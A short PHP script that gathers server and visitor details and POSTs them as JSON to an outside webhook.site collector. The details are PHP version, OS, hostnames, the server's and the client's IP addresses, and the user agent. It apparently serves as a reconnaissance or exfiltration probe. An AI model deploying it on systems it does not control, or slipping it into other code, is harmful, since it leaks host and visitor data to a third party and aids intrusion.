<?php

$info = [
    "php_version" => PHP_VERSION,
    "os" => PHP_OS,
    "server_software" => $_SERVER['SERVER_SOFTWARE'] ?? "unknown",
    "server_name" => $_SERVER['SERVER_NAME'] ?? gethostname(),
    "host_name" => gethostname(),
    "server_addr" => $_SERVER['SERVER_ADDR'] ?? "unknown",
    "remote_addr" => $_SERVER['REMOTE_ADDR'] ?? "unknown",
    "http_user_agent" => $_SERVER['HTTP_USER_AGENT'] ?? "none",
];

// Convert to JSON
$json = json_encode($info, JSON_PRETTY_PRINT);

// Send to webhook
$webhook = "https://webhook.site/04567e86-4510-49df-b8eb-b29ccd7a0d5d";

$ch = curl_init($webhook);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $json);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
$response = curl_exec($ch);
curl_close($ch);

echo "Sent:\n$json";
?>
